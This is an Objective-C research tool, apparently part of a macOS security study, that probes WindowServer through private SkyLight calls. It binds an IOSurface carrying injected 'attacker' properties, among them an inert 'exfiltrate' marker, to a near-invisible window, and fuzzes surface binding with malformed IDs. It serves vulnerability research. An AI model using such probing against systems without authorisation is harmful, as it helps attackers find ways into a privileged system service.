// ============================================================================
// WindowServer Surface Binding with IOSurface Property Injection
// Creates a CGS window, adds a surface, binds an IOSurface with injected
// properties, and observes WindowServer's behavior.
//
// Phase 18.2 — WindowServer IOSurface Property Consumption Analysis
// ============================================================================

#import <Cocoa/Cocoa.h>
#import <IOSurface/IOSurface.h>
#import <CoreGraphics/CoreGraphics.h>
#include <dlfcn.h>

typedef uint32_t CGSConnectionID;
typedef uint32_t CGSWindowID;
typedef uint32_t CGSSurfaceID;

static void *skylight = NULL;

// Function pointer types
typedef CGSConnectionID (*CGSMainConnectionIDFunc)(void);
typedef CGError (*CGSNewWindowFunc)(CGSConnectionID cid, int backingType, float x, float y, CGSConnectionID region, CGSWindowID *wid);
typedef CGError (*CGSAddSurfaceFunc)(CGSConnectionID cid, CGSWindowID wid, CGSSurfaceID *sid);
typedef CGError (*CGSSetSurfaceBoundsFunc)(CGSConnectionID cid, CGSWindowID wid, CGSSurfaceID sid, CGRect bounds);
typedef CGError (*CGSBindSurfaceFunc)(CGSConnectionID cid, CGSWindowID wid, CGSSurfaceID sid, int iosurface_id, int x, int y, unsigned int
 opts);
typedef CGError (*CGSOrderSurfaceFunc)(CGSConnectionID cid, CGSWindowID wid, CGSSurfaceID sid, int order, int relative);
typedef CGError (*CGSSetWindowAlphaFunc)(CGSConnectionID cid, CGSWindowID wid, float alpha);
typedef CGError (*CGSGetSurfaceCountFunc)(CGSConnectionID cid, CGSWindowID wid, int *count);
typedef CGError (*CGSGetSurfaceListFunc)(CGSConnectionID cid, CGSWindowID wid, CGSSurfaceID *list, int max, int *count);
typedef CGError (*SLSSetSurfacePropertyFunc)(CGSConnectionID cid, CGSWindowID wid, CGSSurfaceID sid, CFStringRef key, CFTypeRef value);
typedef CGError (*SLSSetSurfaceColorSpaceFunc)(CGSConnectionID cid, CGSWindowID wid, CGSSurfaceID sid, CGColorSpaceRef cs);

#define LOAD_FUNC(name) name##Func p_##name = (name##Func)dlsym(skylight, #name)

static void testBindInjectedSurface(void) {
    printf("=== WindowServer Surface Binding with Injected Properties ===\n\n");

    LOAD_FUNC(CGSMainConnectionID);
    LOAD_FUNC(CGSNewWindow);
    LOAD_FUNC(CGSAddSurface);
    LOAD_FUNC(CGSSetSurfaceBounds);
    LOAD_FUNC(CGSBindSurface);
    LOAD_FUNC(CGSOrderSurface);
    LOAD_FUNC(CGSSetWindowAlpha);
    LOAD_FUNC(CGSGetSurfaceCount);
    LOAD_FUNC(CGSGetSurfaceList);
    LOAD_FUNC(SLSSetSurfaceProperty);
    LOAD_FUNC(SLSSetSurfaceColorSpace);

    if (!p_CGSMainConnectionID || !p_CGSAddSurface || !p_CGSBindSurface) {
        printf("  [-] Required SkyLight functions not found\n");
        return;
    }

    CGSConnectionID cid = p_CGSMainConnectionID();
    printf("  CGS Connection: %u\n", cid);

    // Step 1: Create IOSurface with attacker-controlled properties
    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @256,
        (id)kIOSurfaceHeight: @256,
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @0x42475241,
    };
    IOSurfaceRef surface = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    if (!surface) {
        printf("  [-] IOSurface creation failed\n");
        return;
    }

    // Fill with pattern
    IOSurfaceLock(surface, 0, NULL);
    uint32_t *pixels = IOSurfaceGetBaseAddress(surface);
    for (int i = 0; i < 256 * 256; i++) {
        pixels[i] = 0xFF00FF00; // Green BGRA
    }
    IOSurfaceUnlock(surface, 0, NULL);

    IOSurfaceID surfaceId = IOSurfaceGetID(surface);
    printf("  [+] IOSurface ID=%u created (256x256 green)\n", surfaceId);

    // Inject properties before binding
    struct { const char *key; CFTypeRef val; } injections[] = {
        {"com.apple.iosurface.protected-content", (__bridge CFTypeRef)@YES},
        {"SurfaceIsSecure", (__bridge CFTypeRef)@YES},
        {"SurfaceIsCompressed", (__bridge CFTypeRef)@YES},
        {"IOSurfaceColorSpace", (__bridge CFTypeRef)@"evil-colorspace"},
        {"attacker.data", (__bridge CFTypeRef)@{@"cmd": @"exfiltrate", @"target": @"all"}},
    };

    for (int i = 0; i < 5; i++) {
        CFStringRef key = CFStringCreateWithCString(NULL, injections[i].key, kCFStringEncodingUTF8);
        IOSurfaceSetValue(surface, key, injections[i].val);
        CFRelease(key);
    }
    printf("  [+] 5 attacker properties injected\n");

    // Step 2: Create a CGS window
    CGSWindowID wid = 0;

    // Method: Use NSWindow to create window, then get CGS window ID
    @autoreleasepool {
        NSWindow *window = [[NSWindow alloc]
            initWithContentRect:NSMakeRect(100, 100, 256, 256)
                      styleMask:NSWindowStyleMaskBorderless
                        backing:NSBackingStoreBuffered
                          defer:NO];
        [window setBackgroundColor:[NSColor clearColor]];
        [window setOpaque:NO];
        [window setAlphaValue:0.01]; // Nearly invisible
        [window setLevel:NSNormalWindowLevel];

        wid = (CGSWindowID)[window windowNumber];
        printf("  [+] Window created (ID=%u)\n", wid);

        // Step 3: Add a surface to the window
        CGSSurfaceID csid = 0;
        CGError err;

        if (p_CGSAddSurface) {
            err = p_CGSAddSurface(cid, wid, &csid);
            printf("  CGSAddSurface: err=%d, surfaceID=%u\n", err, csid);

            if (err == 0 && csid > 0) {
                // Set surface bounds
                if (p_CGSSetSurfaceBounds) {
                    err = p_CGSSetSurfaceBounds(cid, wid, csid, CGRectMake(0, 0, 256, 256));
                    printf("  CGSSetSurfaceBounds: err=%d\n", err);
                }

                // Bind our IOSurface (with injected properties) to the window surface
                if (p_CGSBindSurface) {
                    // Try various bind signatures
                    err = p_CGSBindSurface(cid, wid, csid, (int)surfaceId, 0, 0, 0);
                    printf("  CGSBindSurface(IOSurface ID=%u): err=%d\n", surfaceId, err);

                    if (err == 0) {
                        printf("\n  [!!!] IOSurface with injected properties BOUND to WindowServer!\n");
                        printf("  WindowServer is now compositing a surface with:\n");
                        printf("    protected-content = YES\n");
                        printf("    SurfaceIsSecure = YES\n");
                        printf("    SurfaceIsCompressed = YES\n");
                        printf("    IOSurfaceColorSpace = evil-colorspace\n");
                        printf("    attacker.data = {cmd: exfiltrate}\n");
                    }
                }

                // Order the surface
                if (p_CGSOrderSurface) {
                    err = p_CGSOrderSurface(cid, wid, csid, 1, 0);
                    printf("  CGSOrderSurface: err=%d\n", err);
                }

                // Try setting surface properties via SkyLight
                if (p_SLSSetSurfaceProperty) {
                    printf("\n  [*] Testing SLSSetSurfaceProperty...\n");
                    err = p_SLSSetSurfaceProperty(cid, wid, csid,
                        CFSTR("kCGSSurfaceIsOpaque"), (__bridge CFTypeRef)@YES);
                    printf("    kCGSSurfaceIsOpaque: err=%d\n", err);

                    err = p_SLSSetSurfaceProperty(cid, wid, csid,
                        CFSTR("attacker.ws-property"), (__bridge CFTypeRef)@"INJECTED_VIA_SLS");
                    printf("    attacker.ws-property: err=%d\n", err);
                }

                // Set color space
                if (p_SLSSetSurfaceColorSpace) {
                    CGColorSpaceRef cs = CGColorSpaceCreateDeviceRGB();
                    err = p_SLSSetSurfaceColorSpace(cid, wid, csid, cs);
                    printf("  SLSSetSurfaceColorSpace: err=%d\n", err);
                    CGColorSpaceRelease(cs);
                }

                // Check surface count
                if (p_CGSGetSurfaceCount) {
                    int scount = 0;
                    err = p_CGSGetSurfaceCount(cid, wid, &scount);
                    printf("  Window surface count: %d (err=%d)\n", scount, err);
                }
            }
        }

        // Step 4: Make window visible and let WindowServer process it
        [window orderFront:nil];
        printf("\n  [*] Window ordered front — WindowServer is now compositing\n");

        // Brief sleep to let WindowServer process
        [NSThread sleepForTimeInterval:0.5];

        // Step 5: Check if any properties were stripped or modified
        printf("\n  [*] Checking IOSurface properties after WindowServer binding...\n");
        NSDictionary *allProps = (__bridge_transfer NSDictionary *)IOSurfaceCopyAllValues(surface);
        printf("  Total properties: %lu\n", (unsigned long)allProps.count);
        for (NSString *key in [allProps.allKeys sortedArrayUsingSelector:@selector(compare:)]) {
            NSString *val = [allProps[key] description];
            if (val.length > 80) val = [[val substringToIndex:77] stringByAppendingString:@"..."];
            printf("    %s = %s\n", [key UTF8String], [val UTF8String]);
        }

        // Cleanup
        [window close];
    }

    CFRelease(surface);
}

// --- Test CGSBindSurface with malformed IOSurface IDs ---
static void testMalformedBind(void) {
    printf("=== Malformed IOSurface ID Binding ===\n\n");

    LOAD_FUNC(CGSMainConnectionID);
    LOAD_FUNC(CGSAddSurface);
    LOAD_FUNC(CGSBindSurface);

    if (!p_CGSMainConnectionID || !p_CGSAddSurface || !p_CGSBindSurface) {
        printf("  [-] Required functions not found\n");
        return;
    }

    CGSConnectionID cid = p_CGSMainConnectionID();

    // Create a window
    NSWindow *window = [[NSWindow alloc]
        initWithContentRect:NSMakeRect(0, 0, 1, 1)
                  styleMask:NSWindowStyleMaskBorderless
                    backing:NSBackingStoreBuffered
                      defer:NO];
    CGSWindowID wid = (CGSWindowID)[window windowNumber];

    CGSSurfaceID csid = 0;
    CGError err = p_CGSAddSurface(cid, wid, &csid);
    printf("  Window %u, Surface %u\n", wid, csid);

    if (err != 0 || csid == 0) {
        printf("  [-] Surface creation failed\n");
        [window close];
        return;
    }

    // Try binding with various IOSurface IDs
    int testIds[] = {0, 1, -1, 0x7FFFFFFF, 0xFFFFFFFF, 999999};
    for (int i = 0; i < 6; i++) {
        err = p_CGSBindSurface(cid, wid, csid, testIds[i], 0, 0, 0);
        printf("  Bind IOSurface ID %11d (0x%08X) → err=%d\n",
               testIds[i], testIds[i], err);
    }

    [window close];
}

static void usage(void) {
    printf("Usage: ws_surface_bind <test>\n\n");
    printf("  bind      — Bind injected IOSurface to WindowServer\n");
    printf("  malformed — Test malformed IOSurface ID binding\n");
    printf("  all       — Both tests\n");
}

int main(int argc, const char *argv[]) {
    @autoreleasepool {
        [NSApplication sharedApplication]; // Required for window creation

        skylight = dlopen("/System/Library/PrivateFrameworks/SkyLight.framework/SkyLight", RTLD_LAZY);
        if (!skylight) {
            printf("Failed to load SkyLight\n");
            return 1;
        }

        if (argc < 2) { usage(); return 1; }
        NSString *cmd = [NSString stringWithUTF8String:argv[1]];

        if ([cmd isEqualToString:@"bind"]) {
            testBindInjectedSurface();
        } else if ([cmd isEqualToString:@"malformed"]) {
            testMalformedBind();
        } else if ([cmd isEqualToString:@"all"]) {
            testBindInjectedSurface();
            printf("\n%s\n\n", "============================================================");
            testMalformedBind();
        } else {
            usage();
        }

        dlclose(skylight);
    }
    return 0;
}
